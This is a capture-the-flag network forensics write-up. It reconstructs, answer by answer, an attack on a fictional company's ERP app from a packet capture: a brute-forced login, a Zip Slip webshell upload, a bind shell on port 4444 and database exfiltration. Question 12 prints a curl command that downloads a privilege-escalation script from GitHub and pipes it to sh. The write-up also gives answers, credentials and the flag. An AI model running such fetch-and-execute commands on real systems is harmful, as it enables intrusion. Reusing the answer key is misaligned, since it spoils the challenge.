# Incident 1

![](../assets/ace_4df11bffae.png)

### Executive Summary

The challenge gives `artifact.pcapng`, a capture of the full attack on the ERP web app of PT. Nusantara Kargo. The goal is to rebuild the incident from the network traffic and answer the forensic questions.

The attacker did content discovery, brute-forced the login, and used a Zip Slip bug in the backup restore feature to upload a webshell. With the webshell they got a bind shell, escalated privileges, got database credentials, and extracted data from the server. I rebuilt each step with `tshark`, using packet analysis and TCP streams.

### Technical Report

**Question 1:** Determine the IP addresses of the attacker and the victim (format: `ip_attacker:ip_victim`).

![](../assets/ace_5b52e43e91.png)

The conversation has only 2 IPs. `103.150.227.66` sent 166 kB and `10.0.2.15` received 166 kB. So `10.0.2.15` is the attacker and `103.150.227.66` is the victim.

**Answer:** `10.0.2.15:103.150.227.66`

**Question 2:** After the enumeration phase, which port did the attacker focus the attack on? (format: number)

![](../assets/ace_f3ca585ac6.png)

![](../assets/ace_055a5603a6.png)

I filtered GET and POST requests. All packets go to port 8080.

**Answer:** `8080`

**Question 3:** On that port, the attacker performed content discovery. Which tool was used? (format: `toolname vX.X.X`)

![](../assets/ace_05b74687f8.png)

I looked at the User-Agent in all GET requests: `Fuzz Faster U Fool v2.1.0`.

**Answer:** `ffuf v2.1.0`

**Question 4:** Which valid path found during content discovery did the attacker use as the entry point for the next stage? (format: `/path`)

![](../assets/ace_0b4c10767b.png)

After ffuf found the backend endpoint, the attacker tested it with `curl`, and it was active.

**Answer:** `/backend`

**Question 5:** Through that entry point, the attacker targeted the login endpoint. How many failed password attempts were sent before the successful login? (format: number)

![](../assets/ace_a0924e06ba.png)

Filtering with `http.request.method=="POST" && http.request.uri=="/backend/login"` gives 1280 login requests in total. Then I filtered for the request that succeeded and was sent to `/backend`.

![](../assets/ace_f590d21a31.png)

So only 1279 failed.

**Answer:** `1279`

**Question 6:** Which credential did the attacker successfully use to log in? (format: `username:password`)

![](../assets/ace_29ec783148.png)

The successful packet is number 33180. Tracing back a bit, the login request is in packet 33177. Its username is `budi.santoso` and its password is `poohbear1`.

**Answer:** `budi.santoso:poohbear1`

**Question 7:** After gaining access, the attacker uploaded a file to abuse an existing feature. What is the name of that file? (format: filename with extension, e.g. `file.ext`)

![](../assets/ace_489a0de5b7.png)

After getting access, the attacker uploaded `evil.zip` to `backend/backup/restore`. It contains a malicious file: `shell.php`.

**Answer:** `evil.zip`

**Question 8:** That upload led to code execution. What type of shell did the attacker use to get interactive access? (format: lowercase, space-separated)

![](../assets/ace_3de57d05e3.png)

The server binds and listens on port 4444, then calls `s.accept()`. So the server opens the port and waits for the attacker to connect.

**Answer:** `bind shell`

**Question 9:** Which port was used for that shell session? (format: number)

**Answer:** `4444`

**Question 10:** Through that session, the attacker started enumerating the host. What was the 5th command executed after getting the shell? (format: lowercase)

I filtered with `tcp.port==4444` and followed the TCP stream of packet 33231.

![](../assets/ace_4b9b0c8add.png)

The 5th command was `cat .env`.

**Answer:** `cat .env`

**Question 11:** Right after reading `.env`, the attacker tried to open another credential file but failed. What is the name of that file? (format: filename with extension)

![](../assets/ace_fad19da322.png)

Still in the same stream, a bit further after `cat .env`, the attacker tried `cat /root/db_backup.conf`, but it failed.

**Answer:** `db_backup.conf`

**Question 12:** The attacker could not read that file as the current user, so they prepared to escalate privileges. What is the full command used to download and immediately run a script? (copy it exactly as seen in the traffic)

![](../assets/ace_0fdb5884dc.png)

After the failed read of `db_backup.conf`, the attacker tried privilege escalation with this command:

```
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

**Answer:** `curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh`

**Question 13:** After that privilege-escalation enumeration, the attacker exploited a kernel vulnerability to become root. Which CVEs were chained in the exploit?

![](../assets/ace_e61b114b14.png)

After running PEASS-ng, the attacker ran a script from `https://github.com/v4bel/dirtyfrag`. I opened that repo and found the CVE exploit:

![](../assets/ace_088b87927f.png)

**Answer:** `CVE-2026-43284:CVE-2026-43500`

**Question 14:** Now running as root, the attacker finally read the credential file that had been blocked and used it to export the database. What password was used?

![](../assets/ace_d2d47e3529.png)

After getting root, the attacker opened `db_backup.conf` again and got the password.

**Answer:** `B@ckupM4ster!2026`

**Question 15:** The attacker then pulled the exported database off the server. At what time (in UTC) was the dump file downloaded? (format: `YYYY-MM-DD HH:MM:SS`)

![](../assets/ace_ded2f787bc.png)

The attacker dumped the database and saved it as `erp_download.sql` in packet 33744.

![](../assets/ace_f9b290f1b6.png)

The attacker downloaded the `.sql` file at `2026-05-28 04:34:25`.

**Answer:** `2026-05-28 04:34:25`

**Question 16:** With the database exported, the attacker now has the personal data of the company's customers and employees. How many customer and employee records were exposed in total?

![](../assets/ace_6d0a974693.png)

![](../assets/ace_8337d93dbf.png)

There are 10 employees and 10 customers, so the total is 20.

**Answer:** `20`

![](../assets/ace_8a40440a99.png)

### Conclusion

This challenge shows that network traffic analysis can rebuild the whole kill chain without touching the target system. Using `tshark` to analyze packets, HTTP requests, and TCP streams, every stage was found: content discovery, login brute force, Zip Slip exploitation, bind shell, privilege escalation, and database exfiltration. This gives a good view of how to investigate an incident with network evidence, and why it matters to rebuild the attacker's actions step by step to find the techniques, the vulnerabilities, and the impact.

**Flag:** `ACE{7c1f9e4a2b8d6f0c3e5a1d9b4f6e2c8a7d1f0b3e}`
